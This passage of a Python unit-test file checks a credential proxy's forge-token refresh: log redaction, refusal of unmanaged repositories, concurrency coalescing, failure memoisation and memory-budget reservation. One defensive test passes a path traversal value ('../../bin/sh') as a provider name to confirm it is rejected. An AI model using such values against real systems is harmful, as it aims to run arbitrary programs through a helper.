        token = "ghs_" + "B" * 36
        _, logs = self._refresh(self._failure("y" * 990 + token))

        self.assertNotIn("ghs_", logs[0])
        self.assertNotIn("B" * 20, logs[0])

    def test_an_unmanaged_repository_never_reaches_the_helper(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []
        executor.execute_internal = lambda argv: calls.append(argv)
        with mock.patch.object(
            credential_proxy, "repository_is_managed", return_value=False
        ):
            with self.assertRaises(PermissionError):
                executor.refresh_forge_credential("github", "someone-else/infra")
        self.assertEqual(calls, [])

    def test_a_provider_name_cannot_reach_out_of_the_helper_directory(self):
        # The provider comes from a forge class today rather than from a
        # request. The grammar is what keeps that true if a route ever passes
        # one through.
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        executor.execute_internal = lambda argv: self.fail("helper was run")
        for provider in ("../../bin/sh", "git hub", "", "GitHub", "a" * 40):
            with self.subTest(provider=provider):
                with self.assertRaises(ValueError):
                    executor.refresh_forge_credential(provider, "gke-agentic/infra")

    def test_an_absent_helper_is_a_refusal_not_a_no_op(self):
        # A strategy told its credential was made current, when it was not, is
        # a 401 later from inside a clone that reads like a missing repository.
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        executor.execute_internal = lambda argv: self.fail("helper was run")
        brokered = mock.Mock(credential=providers.BrokeredCredential("gitlab", None), hosts=("gitlab.com",))
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True), \
                mock.patch.object(credential_proxy, "_provider_forge", return_value=brokered):
            with self.assertRaises(RuntimeError) as raised:
                executor.refresh_forge_credential("gitlab", "gke-agentic/infra")
        self.assertIn("gitlab", str(raised.exception))

    def test_serializes_concurrent_refreshes_and_coalesces_second_caller(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []
        started_event = threading.Event()

        def slow_execute(argv, cwd=None):
            calls.append(list(argv))
            started_event.set()
            time.sleep(0.05)
            return credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="",
                stderr="",
                duration_ms=50,
                truncated=False,
                timed_out=False,
            )

        executor.execute_internal = slow_execute
        results = []

        def worker():
            try:
                executor.refresh_forge_credential("github", "gke-agentic/infra")
                results.append("ok")
            except Exception as e:
                results.append(e)

        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            t1 = threading.Thread(target=worker)
            t2 = threading.Thread(target=worker)
            t1.start()
            started_event.wait(timeout=1.0)
            t2.start()
            t1.join(timeout=2.0)
            t2.join(timeout=2.0)

        self.assertEqual(results, ["ok", "ok"])
        # Only one helper execution occurred because the second caller coalesced.
        self.assertEqual(len(calls), 1)

    def test_serializes_concurrent_refreshes_and_fails_queued_waiter_without_rerunning(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []
        started_event = threading.Event()
        t2_queued_event = threading.Event()

        def slow_failing_execute(argv, cwd=None):
            calls.append(list(argv))
            started_event.set()
            t2_queued_event.wait(timeout=2.0)
            return credential_proxy.ExecutionResult(
                exit_code=1,
                stdout="",
                stderr="Minty unavailable",
                duration_ms=50,
                truncated=False,
                timed_out=False,
            )

        executor.execute_internal = slow_failing_execute
        results = []

        def worker():
            try:
                executor.refresh_forge_credential("github", "gke-agentic/infra")
                results.append("ok")
            except Exception as e:
                results.append(e)

        real_monotonic = credential_proxy.time.monotonic

        def monotonic_hook():
            val = real_monotonic()
            if threading.current_thread() == t2:
                t2_queued_event.set()
            return val

        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True), \
             mock.patch.object(credential_proxy.time, "monotonic", side_effect=monotonic_hook):
            t1 = threading.Thread(target=worker)
            t2 = threading.Thread(target=worker)
            t1.start()
            started_event.wait(timeout=1.0)
            t2.start()
            t1.join(timeout=2.0)
            t2.join(timeout=2.0)

        # Both callers must fail with the helper error
        self.assertEqual(len(results), 2)
        self.assertIsInstance(results[0], RuntimeError)
        self.assertIsInstance(results[1], RuntimeError)
        # Helper must only execute once: waiter queued during the failure raises without re-running
        self.assertEqual(len(calls), 1)

    def test_serializes_concurrent_refreshes_and_does_not_memoize_timeouts(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []
        started_event = threading.Event()
        t2_queued_event = threading.Event()

        def execute_with_timeout(argv, cwd=None):
            calls.append(list(argv))
            if len(calls) == 1:
                started_event.set()
                t2_queued_event.wait(timeout=2.0)
                return credential_proxy.ExecutionResult(
                    exit_code=124,
                    stdout="",
                    stderr="command timed out after 30s",
                    duration_ms=30000,
                    truncated=False,
                    timed_out=True,
                )
            return credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="gke-agentic/infra\n",
                stderr="",
                duration_ms=10,
                truncated=False,
                timed_out=False,
            )

        executor.execute_internal = execute_with_timeout
        results = []

        def worker():
            try:
                executor.refresh_forge_credential("github", "gke-agentic/infra")
                results.append("ok")
            except Exception as e:
                results.append(e)

        real_monotonic = credential_proxy.time.monotonic

        def monotonic_hook():
            val = real_monotonic()
            if threading.current_thread() == t2:
                t2_queued_event.set()
            return val

        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True), \
             mock.patch.object(credential_proxy.time, "monotonic", side_effect=monotonic_hook):
            t1 = threading.Thread(target=worker)
            t2 = threading.Thread(target=worker)
            t1.start()
            started_event.wait(timeout=1.0)
            t2.start()
            t1.join(timeout=2.0)
            t2.join(timeout=2.0)

        # Thread 1 timed out; Thread 2 queued behind it ran the helper and succeeded.
        self.assertEqual(len(results), 2)
        self.assertIsInstance(results[0], TimeoutError)
        self.assertEqual(results[1], "ok")
        # Helper ran twice: timeout was not memoized, so waiter executed its own helper
        self.assertEqual(len(calls), 2)

    def test_run_forge_helper_raises_timeout_error_when_timed_out(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        executor.execute_internal = lambda argv, cwd=None: credential_proxy.ExecutionResult(
            exit_code=124,
            stdout="",
            stderr="timed out",
            duration_ms=30000,
            truncated=False,
            timed_out=True,
        )
        helper_path = mock.MagicMock(spec=credential_proxy.Path)
        helper_path.is_file.return_value = True
        with self.assertRaises(TimeoutError) as ctx:
            executor._run_forge_helper("github", helper_path, ["repo"], "credential refresh")
        self.assertIn("credential refresh timed out", str(ctx.exception))

    def test_concurrent_refreshes_for_different_orgs_do_not_share_failure(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []
        started_event = threading.Event()
        t2_queued_event = threading.Event()

        def execute_side_effect(argv, cwd=None):
            calls.append(list(argv))
            if "org-alpha/repo-a" in argv:
                started_event.set()
                t2_queued_event.wait(timeout=2.0)
                return credential_proxy.ExecutionResult(
                    exit_code=1,
                    stdout="",
                    stderr="Minty unavailable for alpha",
                    duration_ms=50,
                    truncated=False,
                    timed_out=False,
                )
            return credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="org-beta/repo-b\n",
                stderr="",
                duration_ms=10,
                truncated=False,
                timed_out=False,
            )

        executor.execute_internal = execute_side_effect
        results = {}

        def worker(repo):
            try:
                executor.refresh_forge_credential("github", repo)
                results[repo] = "ok"
            except Exception as e:
                results[repo] = e

        real_monotonic = credential_proxy.time.monotonic

        def monotonic_hook():
            val = real_monotonic()
            if threading.current_thread() == t2:
                t2_queued_event.set()
            return val

        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True), \
             mock.patch.object(credential_proxy.time, "monotonic", side_effect=monotonic_hook):
            t1 = threading.Thread(target=worker, args=("org-alpha/repo-a",))
            t2 = threading.Thread(target=worker, args=("org-beta/repo-b",))
            t1.start()
            started_event.wait(timeout=1.0)
            t2.start()
            t1.join(timeout=2.0)
            t2.join(timeout=2.0)

        # Worker 1 failed with helper error; Worker 2 succeeded for its own org
        self.assertIsInstance(results["org-alpha/repo-a"], RuntimeError)
        self.assertEqual(results["org-beta/repo-b"], "ok")
        # Helper ran twice: once for alpha (which failed) and once for beta (which succeeded)
        self.assertEqual(len(calls), 2)

    def test_coalesces_subsequent_refresh_within_coalesce_window(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []
        executor.execute_internal = lambda argv, cwd=None: (
            calls.append(list(argv))
            or credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="",
                stderr="",
                duration_ms=5,
                truncated=False,
                timed_out=False,
            )
        )
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            executor.refresh_forge_credential("github", "gke-agentic/infra")
            # Immediate second call for the same repo (differing only in casing/spaces)
            executor.refresh_forge_credential("github", " GKE-AGENTIC/INFRA ")

        self.assertEqual(len(calls), 1)

    def test_distinct_repositories_in_same_org_coalesce_when_in_minted_scope(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []
        executor.execute_internal = lambda argv, cwd=None: (
            calls.append(list(argv))
            or credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="gke-agentic/repo-a\ngke-agentic/repo-b\n",
                stderr="",
                duration_ms=5,
                truncated=False,
                timed_out=False,
            )
        )
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            executor.refresh_forge_credential("github", "gke-agentic/repo-a")
            # When helper scoped both repos into the token, second repo coalesces
            executor.refresh_forge_credential("github", "gke-agentic/repo-b")

        self.assertEqual(len(calls), 1)

    def test_sibling_repository_not_in_minted_scope_runs_and_does_not_coalesce(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []
        executor.execute_internal = lambda argv, cwd=None: (
            calls.append(list(argv))
            or credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="gke-agentic/repo-a\n",
                stderr="",
                duration_ms=5,
                truncated=False,
                timed_out=False,
            )
        )
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            executor.refresh_forge_credential("github", "gke-agentic/repo-a")
            # Helper scoped only repo-a (e.g. expansion failed or repo-b not yet registered),
            # so repo-b does NOT coalesce and executes helper
            executor.refresh_forge_credential("github", "gke-agentic/repo-b")

        self.assertEqual(len(calls), 2)

    def test_managed_repos_expansion_growth_two_call_sequence(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []

        def grow_scope(argv, cwd=None):
            calls.append(list(argv))
            if len(calls) == 1:
                return credential_proxy.ExecutionResult(
                    exit_code=0,
                    stdout="gke-agentic/repo-a\n",
                    stderr="",
                    duration_ms=5,
                    truncated=False,
                    timed_out=False,
                )
            return credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="gke-agentic/repo-a\ngke-agentic/repo-b\n",
                stderr="",
                duration_ms=5,
                truncated=False,
                timed_out=False,
            )

        executor.execute_internal = grow_scope
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            # 1. repo-a refreshed at t=0 when token only scoped repo-a
            executor.refresh_forge_credential("github", "gke-agentic/repo-a")
            self.assertEqual(len(calls), 1)

            # 2. repo-b arrives; not in cached scope, so it runs helper
            executor.refresh_forge_credential("github", "gke-agentic/repo-b")
            self.assertEqual(len(calls), 2)

            # 3. repo-a arrives within coalesce window; now in expanded scope, coalesces
            executor.refresh_forge_credential("github", "gke-agentic/repo-a")
            self.assertEqual(len(calls), 2)

    def test_distinct_organizations_both_run_and_invalidate_coalesce(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []
        executor.execute_internal = lambda argv, cwd=None: (
            calls.append(list(argv))
            or credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="",
                stderr="",
                duration_ms=5,
                truncated=False,
                timed_out=False,
            )
        )
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            executor.refresh_forge_credential("github", "org-alpha/repo-a")
            # Different organization replaces the pod-wide slot and must run
            executor.refresh_forge_credential("github", "org-beta/repo-b")
            # Requesting org-alpha again must run because org-beta replaced the slot
            executor.refresh_forge_credential("github", "org-alpha/repo-a")

        self.assertEqual(len(calls), 3)

    def test_cold_start_does_not_coalesce_at_monotonic_zero(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []
        executor.execute_internal = lambda argv, cwd=None: (
            calls.append(list(argv))
            or credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="",
                stderr="",
                duration_ms=5,
                truncated=False,
                timed_out=False,
            )
        )
        # Simulate cold node start where time.monotonic() < 30s
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True), \
             mock.patch.object(credential_proxy.time, "monotonic", return_value=5.0):
            executor.refresh_forge_credential("github", "gke-agentic/infra")

        self.assertEqual(len(calls), 1)

    def test_failed_refresh_does_not_coalesce_next_attempt(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []

        def fail_then_succeed(argv, cwd=None):
            calls.append(list(argv))
            if len(calls) == 1:
                return credential_proxy.ExecutionResult(
                    exit_code=1,
                    stdout="",
                    stderr="transient error",
                    duration_ms=5,
                    truncated=False,
                    timed_out=False,
                )
            return credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="",
                stderr="",
                duration_ms=5,
                truncated=False,
                timed_out=False,
            )

        executor.execute_internal = fail_then_succeed
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            with self.assertRaises(RuntimeError):
                executor.refresh_forge_credential("github", "gke-agentic/infra")
            # Second attempt must run and succeed, not coalesce the failure
            executor.refresh_forge_credential("github", "gke-agentic/infra")

        self.assertEqual(len(calls), 2)

    def test_coalesce_window_expires_after_30_seconds(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []
        executor.execute_internal = lambda argv, cwd=None: (
            calls.append(list(argv))
            or credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="",
                stderr="",
                duration_ms=5,
                truncated=False,
                timed_out=False,
            )
        )
        # Call 1 at 100.0: runs helper (reads: queued_at, lock-free check, check under the lock, record)
        # Call 2 at 120.0: within 30s window (reads: queued_at, lock-free check; coalesces and returns)
        # Call 3 at 140.0: 40s after Call 1, 20s after Call 2 (reads: queued_at, lock-free check, check, record)
        # A fixed window runs the helper on Call 1 and Call 3 (len(calls) == 2).
        # A sliding window (if cache write was hoisted above the coalesce return) would record 120.0 on Call 2,
        # causing Call 3 (140.0 - 120.0 = 20s < 30s) to coalesce (len(calls) == 1).
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True), \
             mock.patch.object(credential_proxy.time, "monotonic", side_effect=[100.0, 100.0, 100.0, 100.0, 120.0, 120.0, 140.0, 140.0, 140.0, 140.0]):
            executor.refresh_forge_credential("github", "gke-agentic/infra")
            executor.refresh_forge_credential("github", "gke-agentic/infra")
            executor.refresh_forge_credential("github", "gke-agentic/infra")

        self.assertEqual(len(calls), 2)

    def test_failed_refresh_for_different_org_drops_cache_entry(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []

        def handle_call(argv, cwd=None):
            calls.append(list(argv))
            # Second call (org-beta) fails after potentially modifying token slot
            if len(calls) == 2:
                return credential_proxy.ExecutionResult(
                    exit_code=1,
                    stdout="",
                    stderr="setup-git failed",
                    duration_ms=5,
                    truncated=False,
                    timed_out=False,
                )
            return credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="",
                stderr="",
                duration_ms=5,
                truncated=False,
                timed_out=False,
            )

        executor.execute_internal = handle_call
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            # 1. First refresh for org-alpha succeeds
            executor.refresh_forge_credential("github", "org-alpha/repo-a")
            # 2. Second refresh for org-beta fails
            with self.assertRaises(RuntimeError):
                executor.refresh_forge_credential("github", "org-beta/repo-b")
            # 3. Third refresh for org-alpha must run again because the failed refresh
            # dropped the provider entry (preventing false coalesce onto replaced slot)
            executor.refresh_forge_credential("github", "org-alpha/repo-a")

        self.assertEqual(len(calls), 3)

    def test_successful_refresh_clears_failure_memo_for_earlier_queued_waiter(self):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []

        def handle_call(argv, cwd=None):
            calls.append(list(argv))
            if len(calls) == 1:
                return credential_proxy.ExecutionResult(
                    exit_code=1,
                    stdout="",
                    stderr="temporary helper outage",
                    duration_ms=5,
                    truncated=False,
                    timed_out=False,
                )
            return credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="gke-agentic/infra\n",
                stderr="",
                duration_ms=5,
                truncated=False,
                timed_out=False,
            )

        executor.execute_internal = handle_call

        # Call 1 for gke-agentic/infra fails at 100.0 (queued_at=100.0, now=100.0, failed_at=100.0)
        # Call 2 for gke-agentic/infra succeeds at 101.0 (queued_at=101.0, now=101.0, success_at=101.0)
        #   -> clears the repository's failure memo and records scope {gke-agentic/infra}
        # Call 3 for gke-agentic/infra queued at 50.0 (before Call 1 failed), acquires lock at 1000.0:
        #   -> the coalesce window on Call 2's token has passed, so it does not coalesce
        #   -> failure memo was cleared on Call 2 success, so Call 3 does not raise stale error
        #   -> Call 3 executes helper and succeeds (len(calls) == 3)
        # If the pop on success is deleted, Call 3 finds Call 1's memo (100.0 >= 50.0) and raises RuntimeError.
        later = 101.0 + credential_proxy.FORGE_REFRESH_COALESCE_SECONDS + 1.0
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True), \
             mock.patch.object(credential_proxy.time, "monotonic", side_effect=[
                 100.0, 100.0, 100.0, 100.0,  # Call 1: queued_at, lock-free now, now, failed_at
                 101.0, 101.0, 101.0, 101.0,  # Call 2: queued_at, lock-free now, now, success_at
                 50.0, later, later, later,   # Call 3: queued_at, lock-free now, now, success_at
             ]):
            with self.assertRaises(RuntimeError):
                executor.refresh_forge_credential("github", "gke-agentic/infra")
            executor.refresh_forge_credential("github", "gke-agentic/infra")
            executor.refresh_forge_credential("github", "gke-agentic/infra")

        self.assertEqual(len(calls), 3)

    def test_a_failed_refresh_for_one_repository_is_not_handed_to_another_in_its_organisation(self):
        # The helper mints for the one repository named, so a failure for
        # gke-agentic/broken says nothing about gke-agentic/good: a caller
        # for the second repository that queued before the first one failed
        # runs the helper rather than re-raising the first one's error.
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        calls = []

        def handle_call(argv, cwd=None):
            calls.append(list(argv))
            if len(calls) == 1:
                return credential_proxy.ExecutionResult(
                    exit_code=1,
                    stdout="",
                    stderr="no policy for gke-agentic/broken",
                    duration_ms=5,
                    truncated=False,
                    timed_out=False,
                )
            return credential_proxy.ExecutionResult(
                exit_code=0,
                stdout="gke-agentic/good\n",
                stderr="",
                duration_ms=5,
                truncated=False,
                timed_out=False,
            )

        executor.execute_internal = handle_call

        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True), \
             mock.patch.object(credential_proxy.time, "monotonic", side_effect=[
                 100.0, 100.0, 100.0, 100.0,  # broken: queued_at, lock-free now, now, failed_at
                 50.0, 101.0, 101.0, 101.0,   # good, queued before the failure: queued_at, lock-free now, now, success_at
             ]):
            with self.assertRaises(RuntimeError):
                executor.refresh_forge_credential("github", "gke-agentic/broken")
            executor.refresh_forge_credential("github", "gke-agentic/good")

        self.assertEqual(len(calls), 2)
        self.assertEqual(calls[1][-1], "gke-agentic/good")
        self.assertIn(("github", credential_proxy._provider_forge("github").hosts[0], "gke-agentic/broken"),
                      executor._refresh_failure_cache)

    # ---- Where the child memory budget is charged (design §2.1) -------------

    def _budgeted_executor(self, admits=1):
        """A constructed executor with a budget that admits `admits` slot-taking
        requests, whose helper spawn is faked and whose repository is managed."""
        executor = CommandExecutor(
            timeout_seconds=30,
            max_output_bytes=1024,
            state_dir=str(Path(self.temp_dir.name) / "state"),
        )
        per_request = (
            credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES
            + credential_proxy.OUTPUT_COPIES_PER_COMMAND * executor.max_output_bytes
        )
        executor.memory_limit_bytes = (
            credential_proxy.BROKER_RESIDENT_RESERVE_BYTES
            + admits * per_request
        )
        executor.children_budget_bytes = (
            executor.memory_limit_bytes - credential_proxy.BROKER_RESIDENT_RESERVE_BYTES
        )
        self.assertEqual(admits, executor.requests_the_budget_admits())
        executor.execute_internal = lambda argv, cwd=None: credential_proxy.ExecutionResult(
            exit_code=0, stdout="", stderr="", duration_ms=5, truncated=False, timed_out=False
        )
        managed = mock.patch.object(credential_proxy, "repository_is_managed", return_value=True)
        managed.start()
        self.addCleanup(managed.stop)
        return executor

    def _hold_the_budget(self, executor):
        """Fill the budget from another thread, so this one is not covered."""
        release = threading.Event()
        held = threading.Event()

        def hold():
            with executor.request_slot():
                held.set()
                release.wait(5)

        thread = threading.Thread(target=hold)
        thread.start()
        self.addCleanup(thread.join)
        self.addCleanup(release.set)
        self.assertTrue(held.wait(5))

    def test_a_coalesced_refresh_reserves_nothing_and_never_waits(self):
        executor = self._budgeted_executor(admits=1)
        executor._refresh_cache[("github", "github.com")] = (time.monotonic(), frozenset({"gke-agentic/infra"}))
        self._hold_the_budget(executor)
        held = executor.reserved_bytes
        started = time.monotonic()
        executor.refresh_forge_credential("github", "gke-agentic/infra")
        self.assertLess(time.monotonic() - started, 0.5)
        self.assertEqual(held, executor.reserved_bytes)

    def test_a_refresh_that_runs_the_helper_reserves_under_the_lock(self):
        executor = self._budgeted_executor(admits=1)
        seen = []
        real_run = executor._run_forge_helper

        def record(*args, **kwargs):
            seen.append((executor.reserved_bytes, executor._refresh_lock.locked()))
            return real_run(*args, **kwargs)

        with mock.patch.object(executor, "_run_forge_helper", record):
            executor.refresh_forge_credential("github", "gke-agentic/infra")
        self.assertEqual([(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, True)], seen)
        self.assertEqual(0, executor.reserved_bytes)

    def test_a_refresh_inside_a_vcs_request_takes_no_second_reservation(self):
        executor = self._budgeted_executor(admits=1)
        with executor.request_slot():
            executor.refresh_forge_credential("github", "gke-agentic/infra")
            self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)

    def test_a_refresh_queued_for_the_budget_is_refused_at_the_bound(self):
        executor = self._budgeted_executor(admits=1)
        self._hold_the_budget(executor)
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.2):
            with self.assertRaises(credential_proxy.CommandSlotUnavailable):
                executor.refresh_forge_credential("github", "gke-agentic/infra")
        self.assertFalse(executor._refresh_lock.locked())

    def _wait_until(self, condition):
        """The module's _wait_until at the close wait, for this class's callers."""
        _wait_until(self, condition, lambda: "condition not reached before the deadline")

    def test_the_lock_is_held_while_its_holder_waits_for_the_budget_and_a_second_refresher_waits_on_it_unreserved(self):
        executor = self._budgeted_executor(admits=1)
        entered = threading.Event()
        finish = threading.Event()
        self.addCleanup(finish.set)
        calls = []
        reserved_during_helper = []

        def blocking_helper(*args, **kwargs):
            calls.append(args)
            reserved_during_helper.append(executor.reserved_bytes)
            entered.set()
            finish.wait(5)
            return subprocess.CompletedProcess([], 0, "", "")

        release = threading.Event()
        held = threading.Event()

        def hold():
            with executor.request_slot():
                held.set()
                release.wait(5)

        holder = threading.Thread(target=hold)
        holder.start()
        self.addCleanup(holder.join)
        self.addCleanup(release.set)
        self.assertTrue(held.wait(5))
        one_reservation = executor.reserved_bytes

        with mock.patch.object(executor, "_run_forge_helper", blocking_helper), \
             mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 5):
            first_results = []
            first = self._refresh_in_thread(executor, first_results)
            self._wait_until(lambda: executor.queued_requests > 0)
            self.assertTrue(executor._refresh_lock.locked())
            second_results = []
            second = self._refresh_in_thread(executor, second_results)
            time.sleep(3 * credential_proxy.COMMAND_SLOT_POLL_SECONDS)
            # The second refresher is on the lock, not in the admission queue.
            self.assertTrue(second.is_alive())
            self.assertEqual(1, executor.queued_requests)
            self.assertEqual(one_reservation, executor.reserved_bytes)
            release.set()
            holder.join(5)
            self.assertTrue(entered.wait(5))
            self.assertTrue(second.is_alive())
            self.assertEqual(0, executor.queued_requests)
            self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)
            finish.set()
            first.join(5)
            second.join(5)
        self.assertEqual(["ok"], first_results)
        self.assertEqual(["ok"], second_results)
        self.assertEqual(1, len(calls))
        self.assertEqual([credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES], reserved_during_helper)
        self.assertEqual(0, executor.reserved_bytes)

    def _start_blocking_refresh(self, executor, results, outcome=None):
        """Start a route-path refresh whose helper blocks until the returned
        event is set; `outcome` is what the helper returns, or raises."""
        entered = threading.Event()
        finish = threading.Event()
        calls = []

        def blocking_helper(*args, **kwargs):
            calls.append(args)
            if len(calls) == 1:
                entered.set()
                finish.wait(5)
                if isinstance(outcome, Exception):
                    raise outcome
            return subprocess.CompletedProcess([], 0, "", "")

        patch = mock.patch.object(executor, "_run_forge_helper", blocking_helper)
        patch.start()
        self.addCleanup(patch.stop)
        self.addCleanup(finish.set)
        first = self._refresh_in_thread(executor, results)
        self.assertTrue(entered.wait(5))
        return first, finish, calls

    @staticmethod
    def _refresh_in_thread(executor, results, caller=None):
        def refresh():
            try:
                executor.refresh_forge_credential("github", "gke-agentic/infra", caller=caller)
                results.append("ok")
            except Exception as exc:  # surfaced by the assertions
                results.append(exc)

        thread = threading.Thread(target=refresh)
        thread.start()
        return thread

    def test_late_refreshers_wait_on_the_lock_without_reserving_and_coalesce(self):
        executor = self._budgeted_executor(admits=2)
        results = []
        first, finish, calls = self._start_blocking_refresh(executor, results)
        late_results = []
        second = self._refresh_in_thread(executor, late_results)
        third = self._refresh_in_thread(executor, late_results)
        # Both late arrivals are parked on the lock, holding no reservation.
        time.sleep(3 * credential_proxy.COMMAND_SLOT_POLL_SECONDS)
        self.assertTrue(second.is_alive() and third.is_alive())
        self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)
        finish.set()
        for thread in (first, second, third):
            thread.join(5)
            self.assertFalse(thread.is_alive())
        self.assertEqual(["ok"], results)
        self.assertEqual(["ok", "ok"], late_results)
        self.assertEqual(1, len(calls))
        self.assertEqual(0, executor.reserved_bytes)

    def test_a_waiter_whose_refresh_ended_stale_reserves_and_runs_the_helper_itself(self):
        # A timeout is not memoised, so the cache is still stale when the wait
        # ends and the waiter has a refresh of its own to run.
        executor = self._budgeted_executor(admits=2)
        results = []
        first, finish, calls = self._start_blocking_refresh(
            executor, results, outcome=TimeoutError("credential refresh timed out")
        )
        second_results = []
        second = self._refresh_in_thread(executor, second_results)
        time.sleep(2 * credential_proxy.COMMAND_SLOT_POLL_SECONDS)
        self.assertEqual(1, len(calls))
        self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)
        finish.set()
        first.join(5)
        second.join(5)
        self.assertIsInstance(results[0], TimeoutError)
        self.assertEqual(["ok"], second_results)
        self.assertEqual(2, len(calls))
        self.assertEqual(0, executor.reserved_bytes)

    def test_a_waiter_re_raises_a_failure_recorded_while_it_waited_without_reserving(self):
        executor = self._budgeted_executor(admits=2)
        results = []
        first, finish, calls = self._start_blocking_refresh(
            executor, results, outcome=RuntimeError("Minty unavailable")
        )
        second_results = []
        second = self._refresh_in_thread(executor, second_results)
        time.sleep(2 * credential_proxy.COMMAND_SLOT_POLL_SECONDS)
        reserve = mock.patch.object(executor, "reserve_child_memory", side_effect=AssertionError("reserved"))
        reserve.start()
        self.addCleanup(reserve.stop)
        finish.set()
        first.join(5)
        second.join(5)
        self.assertIsInstance(results[0], RuntimeError)
        self.assertIs(results[0], second_results[0])
        self.assertEqual(1, len(calls))

    def test_a_route_refresher_holds_no_reservation_while_a_vcs_verbs_refresh_runs(self):
        executor = self._budgeted_executor(admits=2)
        entered = threading.Event()
        finish = threading.Event()
        self.addCleanup(finish.set)
        calls = []

        def blocking_helper(*args, **kwargs):
            calls.append(args)
            entered.set()
            finish.wait(5)
            return subprocess.CompletedProcess([], 0, "", "")

        covered_results = []

        def vcs_verb():
            try:
                with executor.request_slot():
                    executor.refresh_forge_credential("github", "gke-agentic/infra")
                covered_results.append("ok")
            except Exception as exc:  # surfaced by the assertions
                covered_results.append(exc)

        with mock.patch.object(executor, "_run_forge_helper", blocking_helper):
            covered = threading.Thread(target=vcs_verb)
            covered.start()
            self.assertTrue(entered.wait(5))
            route_results = []
            route = self._refresh_in_thread(executor, route_results)
            time.sleep(3 * credential_proxy.COMMAND_SLOT_POLL_SECONDS)
            self.assertTrue(route.is_alive())
            # The vcs verb's reservation alone; the route caller is on the lock.
            self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)
            self.assertEqual(0, executor.queued_requests)
            finish.set()
            covered.join(5)
            route.join(5)
        self.assertEqual(["ok"], covered_results)
        self.assertEqual(["ok"], route_results)
        self.assertEqual(1, len(calls))
        self.assertEqual(0, executor.reserved_bytes)

    def test_a_vcs_verb_with_a_current_cache_returns_without_the_lock(self):
        executor = self._budgeted_executor(admits=1)
        executor._refresh_cache[("github", "github.com")] = (time.monotonic(), frozenset({"gke-agentic/infra"}))
        executor._refresh_lock.acquire()
        self.addCleanup(executor._refresh_lock.release)
        helper = mock.patch.object(executor, "_run_forge_helper", side_effect=AssertionError("ran the helper"))
        helper.start()
        self.addCleanup(helper.stop)
        results = []

        def vcs_verb():
            try:
                with executor.request_slot():
                    executor.refresh_forge_credential("github", "gke-agentic/infra")
                results.append("ok")
            except Exception as exc:  # surfaced by the assertions
                results.append(exc)

        verb = threading.Thread(target=vcs_verb, daemon=True)
        verb.start()
        verb.join(5)
